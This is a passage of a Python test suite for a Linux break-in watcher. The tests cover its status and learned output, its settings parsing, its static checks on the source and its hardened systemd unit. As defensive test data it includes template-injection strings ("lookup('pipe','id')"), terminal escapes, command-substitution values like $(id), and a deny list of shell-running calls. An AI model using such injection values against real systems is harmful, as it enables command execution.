        self.assertEqual((r.returncode, r.stderr), (0, ""))
        return json.loads(r.stdout)

    def test_status_while_learning_and_after(self):
        """status --json: every key of the contract; the line while learning and after it"""
        self.ran(200, 100, "/usr/bin/git")
        self.ran(300, 3, "/usr/bin/run-parts", cgroup="/system.slice/cron.service")
        # programs that are counted, not judged: of a user's own systemd, in a container, of a login
        self.ran(400, 3, "/usr/bin/dbus-daemon", cgroup="/user.slice/user-1000.slice/user@1000.service/app.slice/dbus.service")
        self.ran(401, 3, "/usr/bin/gpg-agent", cgroup="/user.slice/user-1000.slice/user@1000.service/app.slice/gpg-agent.service")
        self.ran(402, 3, "/usr/bin/sleep", cgroup="/system.slice/docker-0123abcd.scope")
        self.w.stop(FakeKernel([]))
        out = self.status()
        for key in self.KEYS:
            self.assertIn(key, out)
        until = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(T0 + 7 * 86400))
        self.assertEqual(out["line"], "break-in alerts: learning until %s (2 programs of 2 services known)" % until)
        self.assertEqual((out["verdict"], out["mode"], out["learn_from"], out["learn_until"], out["armed_at"]),
                         ("on", "learning", T0, T0 + 7 * 86400, 0))
        self.assertEqual((out["services"], out["programs"], out["execs"], out["marks"], out["marks_failed"]), (2, 2, 5, 3, []))
        self.assertIn("programs seen: 5 since the watcher started (of services 2, of logins 0; of users' own systemd 2 and in "
                      "containers 1: not judged)\n", self.program("status").stdout)
        self.assertEqual((out["overflow"], out["quiet_changes"], out["problems"], out["test_mode"], out["last_alert"]),
                         (0, [], [], False, 0))
        r = self.program("status")
        self.assertEqual(r.returncode, 0)
        self.assertEqual(r.stdout.split("\n")[0], out["line"])
        self.assertIn("watcher:       active", r.stdout)
        self.assertIn("known:         2 programs of 2 services", r.stdout)
        self.assertNotIn("TEST MODE", r.stdout)
        self.w = self.watcher()
        self.arm()
        self.shell(201)
        self.ticks(2)
        self.w.stop(FakeKernel([]))
        out = self.status()
        self.assertEqual(out["line"], "break-in alerts: on since %s (3 programs of 2 services known)"
                         % time.strftime("%Y-%m-%d", time.gmtime(T0 + 7 * 86400)))
        self.assertEqual((out["mode"], out["armed_at"], out["last_alert"]), ("armed", T0 + 7 * 86400, T0 + 7 * 86400 + 2))

    def test_status_of_a_dead_watcher(self):
        """the unit is not active, or the heartbeat is older than 2 minutes: DEAD, exit 3; a problem alone is not dead"""
        self.w.stop()
        self.lab.write("/stub/states", "auto-sec-breakin-watch.service inactive\n")
        out = self.status()
        beat = os.stat(self.lab.state + "/watch.alive").st_mtime
        self.assertEqual(out["verdict"], "dead")
        self.assertEqual(out["line"], "break-in alerts: DEAD since %s (the break-in watcher is not running "
                         "(auto-sec-breakin-watch.service: inactive))" % mod.stamp(beat))
        self.assertEqual(out["since"], int(beat))
        self.assertEqual(self.program("status").returncode, 3)
        self.lab.write("/stub/states", "")
        self.assertEqual(self.status()["verdict"], "on")
        os.utime(self.lab.state + "/watch.alive", (time.time() - 300, time.time() - 300))
        out = self.status()
        self.assertEqual(out["verdict"], "dead")
        self.assertIn("the break-in watcher has not answered since", out["problems"][0])
        os.unlink(self.lab.state + "/watch.alive")
        self.assertIn("has not answered since it was installed", self.status()["line"])
        os.unlink(self.lab.path("/stub/systemctl"))        # no systemctl at all: not known, so not "active"
        self.assertIn("auto-sec-breakin-watch.service: unknown", self.status()["problems"][0])

    def test_status_without_settings(self):
        """no settings file: absent, exit 0 with --json"""
        os.unlink(self.lab.path("/etc/auto-sec/breakin.conf"))
        r = self.program("status", "--json")
        self.assertEqual(r.returncode, 0)
        self.assertEqual(json.loads(r.stdout), {"verdict": "absent", "problems": [],
                                                "line": "break-in alerts: not set up (no /etc/auto-sec/breakin.conf)"})
        r = self.program("status")
        self.assertEqual((r.returncode, r.stdout), (2, "break-in alerts: not set up (no /etc/auto-sec/breakin.conf)\n"))

    def test_status_cleans_what_it_reads(self):
        """an odd or hostile status.json: no error, every string printable and cut, no { }, the lists inside their caps"""
        self.w.stop()
        odd = {"learn_from": "soon", "learn_until": [], "armed_at": None, "services": "many", "programs": {}, "execs": -1.5,
               "marks": True, "marks_failed": ["/mnt/x (fuse: {{ evil }})\x1b[2J"] * 9 + [5, None],
               "quiet_changes": ["2026 {%% raw %%} \n second line %d" % n for n in range(30)],
               "problems": ["p{{ lookup('pipe','id') }}" + "x" * 500, 7, ["a"]], "notes": "abc", "recon": {"a": 1},
               "counts": {"service": "x", "{{k}}": 3}, "overflow": "9", "places": [1], "places_last": "x", "last_alert": "y"}
        self.lab.write("/var/lib/auto-sec/breakin/status.json", json.dumps(odd))
        out = self.status()
        text = json.dumps(out)
        self.assertNotIn("{{", text)
        self.assertNotIn("{%", text)
        self.assertNotIn("\\u001b", text)
        self.assertNotIn("\\n", text)
        self.assertEqual((len(out["marks_failed"]), len(out["quiet_changes"]), len(out["problems"])), (5, 20, 1))
        self.assertEqual(out["marks_failed"][0], "/mnt/x (fuse: (( evil )))?[2J")
        self.assertEqual(len(out["problems"][0]), 200)
        self.assertEqual((out["services"], out["programs"], out["learn_from"], out["marks"], out["overflow"]), (0, 0, 0, 0, 0))
        self.assertEqual(out["verdict"], "on")
        self.assertEqual(out["line"], "break-in alerts: on, the watcher has just started")
        for body in ("", "[]", "{", "null", "\x00\xff"):
            self.lab.write("/var/lib/auto-sec/breakin/status.json", body.encode("latin-1"))
            self.assertEqual(self.status()["verdict"], "on")
            self.assertIn(self.program("status").returncode, (0,))
        for key in self.KEYS:
            self.assertIn(key, out)

    def test_test_mode_is_said(self):
        """test_mode = true: status says TEST MODE"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\ntest_mode = true\n")
        self.assertTrue(self.status()["test_mode"])
        self.assertIn("TEST MODE: `auto-sec-breakin arm` can end the learning time", self.program("status").stdout)

    def test_learned(self):
        """learned --json: sorted, at most 150 services and 30 programs each, the rest counted, every string cleaned"""
        self.w.stop()
        units = {"unit%03d.service" % n: {"/usr/bin/tool": T0} for n in range(170)}
        units["web.service"] = {"/usr/bin/p%02d" % n: T0 for n in range(45)}
        units["a{{ evil }}\x1b.service"] = {"/opt/{%x%}/" + "y" * 300: T0, "/usr/bin/\nid": T0}
        self.lab.write("/var/lib/auto-sec/breakin/known.json", json.dumps({"v": 1, "learn_from": T0, "armed_at": 0, "units": units}))
        r = self.program("learned", "--json")
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        out = json.loads(r.stdout)
        self.assertEqual(sorted(out), ["more_services", "services"])
        self.assertEqual((len(out["services"]), out["more_services"]), (150, 22))
        self.assertEqual([s["unit"] for s in out["services"]], sorted(s["unit"] for s in out["services"]))
        first = out["services"][0]
        self.assertEqual(first["unit"], "a(( evil ))?.service")
        self.assertEqual(first["programs"][0], "/opt/(%x%)/" + "y" * 189)
        self.assertEqual(first["programs"][1], "/usr/bin/?id")
        self.assertEqual(first["more"], 0)
        self.assertNotIn("{", r.stdout[1:].replace('{"', "").replace(", {", "").replace("[{", ""))
        r2 = self.program("learned")
        self.assertEqual(r2.returncode, 0)
        self.assertIn("unit000.service:\n  /usr/bin/tool\n", r2.stdout)
        self.assertIn("... and 22 more services", r2.stdout)
        # web.service is beyond the first 150 here; a file with only that one shows the cap of 30
        self.lab.write("/var/lib/auto-sec/breakin/known.json", json.dumps(
            {"v": 1, "learn_from": T0, "armed_at": 0, "units": {"web.service": units["web.service"]}}))
        out = json.loads(self.program("learned", "--json").stdout)
        self.assertEqual(out, {"more_services": 0, "services": [
            {"unit": "web.service", "programs": ["/usr/bin/p%02d" % n for n in range(30)], "more": 15}]})
        # nothing learned yet, and a damaged file: an empty list, no error
        for body in (None, "{", '{"units": 5}', '{"learn_from": 1, "units": {"a": 5, "b": {"x": "y", "": 1}, "": {"p": 1}}}'):
            if body is None:
                os.unlink(self.lab.state + "/known.json")
            else:
                self.lab.write("/var/lib/auto-sec/breakin/known.json", body)
            r = self.program("learned", "--json")
            self.assertEqual(r.returncode, 0)
            self.assertEqual(json.loads(r.stdout)["more_services"], 0)
        self.assertEqual(json.loads(r.stdout)["services"], [{"unit": "b", "programs": ["x"], "more": 0}])
        self.assertEqual(self.program("learned").returncode, 0)

    def test_probe_without_root(self):
        """probe without the rights it needs: no error, one JSON line with ok false and a reason, exit 1; nothing is left behind"""
        before = sorted(os.listdir(self.lab.state)), sorted(os.listdir(self.lab.queue))
        os.unlink(self.lab.path("/etc/auto-sec/breakin.conf"))     # it reads no settings
        r = subprocess.run([sys.executable, "-I", PROGRAM, "probe"], capture_output=True, text=True, timeout=60)
        self.assertEqual(r.stderr, "")
        self.assertEqual(r.stdout.count("\n"), 1)
        out = json.loads(r.stdout)
        self.assertEqual(sorted(out), ["audit", "fanotify", "ok", "proc_events", "why"])
        self.assertEqual(out["ok"], out["proc_events"] and out["fanotify"])
        self.assertEqual(r.returncode, 0 if out["ok"] else 1)
        self.assertEqual((sorted(os.listdir(self.lab.state)), sorted(os.listdir(self.lab.queue))), before)
        if os.geteuid() == 0:
            print("INFO  commands  probe ran as root here: %s" % r.stdout.strip(), flush=True)
            return
        self.assertEqual((out["ok"], out["fanotify"], r.returncode), (False, False, 1))
        self.assertIn("fanotify: EPERM (not allowed", out["why"])
        self.assertLessEqual(len(out["why"]), 200)
        r = self.program("probe")                          # and with --root: the same
        self.assertEqual((r.returncode, json.loads(r.stdout)["ok"], r.stderr), (1, False, ""))

    def test_watch_without_root(self):
        """watch on a kernel it cannot watch: one line that says why, exit 1, no trace of an error"""
        if os.geteuid() == 0:
            self.skipTest("as root the watcher would start for real")
        r = self.program("watch")
        self.assertEqual(r.returncode, 1)
        self.assertEqual(r.stdout, "")
        self.assertRegex(r.stderr, r"^auto-sec-breakin: this kernel cannot be watched: EPERM \(not allowed[^\n]*\)\n$")

    def test_the_other_commands(self):
        """no command, help, an unknown command"""
        r = self.program()
        self.assertEqual(r.returncode, 2)
        self.assertIn("auto-sec-breakin - auto_sec's break-in alerts: the watcher.", r.stdout)
        self.assertEqual(self.program("--help").returncode, 0)
        r = self.program("delete-everything")
        self.assertEqual((r.returncode, r.stdout, r.stderr), (2, "", "auto-sec-breakin: unknown command\n"))


class TestSettings(Base):
    def settings(self, text):
        self.lab.write("/etc/auto-sec/breakin.conf", text)
        return mod.load_conf()

    def test_the_settings(self):
        """the settings as the role writes them"""
        c = self.settings("# Written by auto_sec (role 08). auto_sec changes this file only while this line is first.\n[breakin]\n"
                      "learning_days = 14\nshow_commands = false\nrecon = false\n"
                      "ignore_units = backup-job.service my-*.service ci-runner?.service user@1000.service a:b.service\n"
                      "# auto_sec's own CI only (written only with autosec_ci on a GitHub Actions controller):\ntest_mode = true\n")
        self.assertEqual(c, {"learning_days": 14, "show_commands": False, "recon": False, "test_mode": True, "present": True, "odd": [],
                             "ignore_units": ["backup-job.service", "my-*.service", "ci-runner?.service", "user@1000.service", "a:b.service"]})
        self.assertEqual(self.settings("[breakin]\n"), {"learning_days": 7, "show_commands": True, "recon": True, "test_mode": False,
                                                        "present": True, "odd": [], "ignore_units": []})

    def test_odd_values_fall_back(self):
        """a missing or odd value falls back to its default: the program never stops because of its settings"""
        for value in ("0", "31", "-1", "7.5", "abc", "007", "1 2", "9999999999999999999999"):
            c = self.settings("[breakin]\nlearning_days = %s\n" % value)
            self.assertEqual((c["learning_days"], c["odd"]), (7, ["learning_days"]), value)
        for value, want in (("1", 1), ("30", 30), ("07", 7)):
            self.assertEqual(self.settings("[breakin]\nlearning_days = %s\n" % value)["learning_days"], want)
        for key, default in (("show_commands", True), ("recon", True), ("test_mode", False)):
            for value in ("yes", "no", "1", "0", "on", "maybe", "true false", "truee"):
                c = self.settings("[breakin]\n%s = %s\n" % (key, value))
                self.assertEqual((c[key], c["odd"]), (default, [key]), (key, value))
            self.assertEqual(self.settings("[breakin]\n%s = TRUE\n" % key)[key], True)
            self.assertEqual(self.settings("[breakin]\n%s = False\n" % key)[key], False)
        c = self.settings("[breakin]\nignore_units = good.service bad/unit.service x;y `id` $(id) %s ok-*.service\n" % ("a" * 129))
        self.assertEqual((c["ignore_units"], c["odd"]), (["good.service", "ok-*.service"], ["ignore_units"]))
        c = self.settings("[breakin]\nignore_units = %s\n" % " ".join("u%d.service" % n for n in range(80)))
        self.assertEqual((len(c["ignore_units"]), c["odd"]), (64, ["ignore_units"]))
        # a file that is no settings file at all
        for body in (b"learning_days = 3\n", b"[breakin\nlearning_days = 3\n", b"\x00\xff\xfe binary \x80", b"[other]\nlearning_days = 3\n",
                     b"[breakin]\nlearning_days = 3\n[breakin]\nlearning_days = 4\n", b"[breakin]\n = 5\n"):
            self.lab.write("/etc/auto-sec/breakin.conf", body)
            c = mod.load_conf()
            self.assertTrue(c["present"])
            self.assertIn(c["learning_days"], (7, 4))
            self.assertEqual((c["show_commands"], c["recon"], c["test_mode"], c["ignore_units"]), (True, True, False, []))
        os.unlink(self.lab.path("/etc/auto-sec/breakin.conf"))
        c = mod.load_conf()
        self.assertEqual((c["present"], c["learning_days"], c["odd"]), (False, 7, []))
        # the watcher runs with the defaults and says what it did not take
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nlearning_days = never\nrecon = perhaps\n")
        w = mod.Watcher(mod.load_conf(), now=self.lab.clock)
        w.start()
        self.assertEqual(w.status()["notes"], ["odd values in /etc/auto-sec/breakin.conf, the defaults are used for: learning_days, recon"])
        self.assertEqual(w.status()["problems"], [])
        self.assertEqual(w.count["errors"], 0)


class TestStatic(unittest.TestCase):
    def setUp(self):
        with open(PROGRAM, encoding="utf-8") as fh:
            self.src = fh.read()
        self.tree = ast.parse(self.src, filename=PROGRAM, feature_version=(3, 10))

    def test_the_header_and_the_syntax(self):
        """line 1 and 2, Python 3.10 syntax, only the standard library, plain ASCII, a docstring that says what it is"""
        lines = self.src.split("\n")
        self.assertEqual(lines[0], "#!/usr/bin/python3 -I")
        self.assertEqual(lines[1], "# Written by auto_sec (role 08). auto_sec changes this file only while this line is second.")
        self.assertTrue(self.src.endswith("\n"))
        self.assertNotIn("\r", self.src)
        self.assertEqual([c for c in self.src if ord(c) > 126 or (ord(c) < 32 and c != "\n")], [])
        compile(self.src, PROGRAM, "exec")
        doc = ast.get_docstring(self.tree)
        for word in ("Limits, said plainly", "Trust:", "--root DIR is for the tests only", "probe", "learned", "arm",
                     "cage"):
            self.assertIn(word, doc)
        imported = set()
        for node in ast.walk(self.tree):
            if isinstance(node, ast.Import):
                imported.update(a.name.split(".")[0] for a in node.names)
            elif isinstance(node, ast.ImportFrom):
                imported.add((node.module or "").split(".")[0])
        self.assertEqual(sorted(imported), ["base64", "configparser", "ctypes", "errno", "fcntl", "fnmatch", "hashlib", "hmac",
                                            "json", "os", "re", "select", "signal", "socket", "stat", "struct", "subprocess",
                                            "sys", "time"])
        self.assertFalse(any(isinstance(n, ast.Match) for n in ast.walk(self.tree)) if hasattr(ast, "Match") else False)

    def test_no_shell_and_no_command_from_a_value_it_read(self):
        """nothing runs a shell or builds a command line from a value it read: one fixed call of systemctl, nothing else"""
        calls = [n for n in ast.walk(self.tree) if isinstance(n, ast.Call)]

        def name(call):
            f = call.func
            if isinstance(f, ast.Attribute) and isinstance(f.value, ast.Name):
                return f.value.id + "." + f.attr
            return f.id if isinstance(f, ast.Name) else ""

        names = [name(c) for c in calls]
        runs = [c for c in calls if name(c).startswith("subprocess.")]
        self.assertEqual([name(c) for c in runs], ["subprocess.run"])
        argv = runs[0].args[0]
        self.assertIsInstance(argv, ast.List)              # a list of words, never one string for a shell
        self.assertEqual(ast.unparse(argv), "[tool('systemctl'), 'is-active', unit]")
        self.assertFalse(any(k.arg == "shell" for k in runs[0].keywords))
        # ... and the unit it asks about is a constant of the program
        asked = [c for c in calls if name(c) == "unit_state"]
        self.assertEqual([ast.unparse(c.args[0]) for c in asked], ["UNIT"])
        for bad in ("os.system", "os.popen", "os.execv", "os.execve", "os.execvp", "os.execl", "os.spawnv", "os.posix_spawn",
                    "os.startfile", "eval", "exec", "compile", "__import__", "pty.spawn", "ctypes.util.find_library"):
            self.assertNotIn(bad, names, bad)
        self.assertNotIn("shell=True", self.src)
        self.assertNotIn("find_library", self.src)         # (it would start ldconfig, gcc and ld to find the C library)
        self.assertEqual(names.count("os.fork"), 1)        # the one child of the kernel test: it ends at once
        # it opens no socket but the two netlink ones, and no file for writing outside its two folders
        sockets = [ast.unparse(c) for c in calls if name(c) == "socket.socket"]
        self.assertEqual(sorted(sockets), ["socket.socket(socket.AF_NETLINK, socket.SOCK_DGRAM, NETLINK_CONNECTOR)",
                                           "socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_AUDIT)"])
        # the audit socket only listens: it sends nothing to the kernel, so it sets no audit rule
        self.assertNotIn("self.audit.send", self.src)
        self.assertEqual(mod.AUDIT_GROUP, 1)
        self.assertNotIn("urllib", self.src)
        self.assertNotIn("http.client", self.src)
        self.assertNotIn("telegram", self.src.lower())     # it talks to nobody: the sender does that

    def test_the_unit_file(self):
        """the unit: the header line, and exactly the settings of the contract"""
        with open(UNIT_FILE, encoding="utf-8") as fh:
            lines = fh.read().split("\n")
        self.assertEqual(lines[0], "# Written by auto_sec (role 08). auto_sec changes this file only while this line is first.")
        self.assertEqual(lines[-1], "")
        self.assertEqual([ln for ln in lines if ln and not ln.startswith("#")], [
            "[Unit]", "Description=auto_sec break-in alerts: the watcher", "[Service]", "Type=simple",
            "ExecStart=/usr/bin/python3 -I /usr/local/sbin/auto-sec-breakin watch", "Restart=always", "RestartSec=5",
            "ExecStopPost=-/usr/bin/systemctl --no-block start auto-sec-notify@%n.service", "NoNewPrivileges=true",
            "ProtectSystem=strict", "ProtectHome=true", "PrivateTmp=true", "ProtectKernelTunables=true",
            "ProtectKernelModules=true", "ProtectKernelLogs=true", "ProtectControlGroups=true", "ProtectClock=true",
            "ProtectHostname=true", "RestrictSUIDSGID=true", "RestrictRealtime=true", "RestrictNamespaces=true",
            "LockPersonality=true", "MemoryDenyWriteExecute=true", "SystemCallArchitectures=native",
            "RestrictAddressFamilies=AF_NETLINK AF_UNIX", "IPAddressDeny=any",
            "CapabilityBoundingSet=CAP_SYS_ADMIN CAP_NET_ADMIN CAP_DAC_READ_SEARCH CAP_SYS_PTRACE CAP_AUDIT_READ",
            "MemoryMax=200M",
            "ReadWritePaths=/var/spool/auto-sec /var/lib/auto-sec/breakin", "[Install]", "WantedBy=multi-user.target"])
        self.assertEqual(mod.UNIT, "auto-sec-breakin-watch.service")
        self.assertNotIn("\r", "\n".join(lines))
        # the program writes nowhere but in the two folders the unit lets it write
        self.assertEqual((mod.STATE, mod.QUEUE), ("/var/lib/auto-sec/breakin", "/var/spool/auto-sec/events"))


class Lines(unittest.TextTestResult):
    """One PASS or FAIL line per test, like the other suites."""

    @staticmethod
    def _name(test):
        cls, meth = test.id().split(".")[-2:]
        return "%-9s %s" % (cls[4:].lower(), test.shortDescription() or meth[5:].replace("_", " "))

    def addSuccess(self, test):
        super().addSuccess(test)
        print("PASS  " + self._name(test), flush=True)

    def addFailure(self, test, err):
        super().addFailure(test, err)
        print("FAIL  " + self._name(test), flush=True)

    def addError(self, test, err):
        super().addError(test, err)
        print("FAIL  %s (error)" % self._name(test), flush=True)

    def addSkip(self, test, reason):
        super().addSkip(test, reason)
        print("INFO  %s: not run here: %s" % (self._name(test), reason), flush=True)


if __name__ == "__main__":
    unittest.main(testRunner=unittest.TextTestRunner(resultclass=Lines, verbosity=0, stream=sys.stderr))
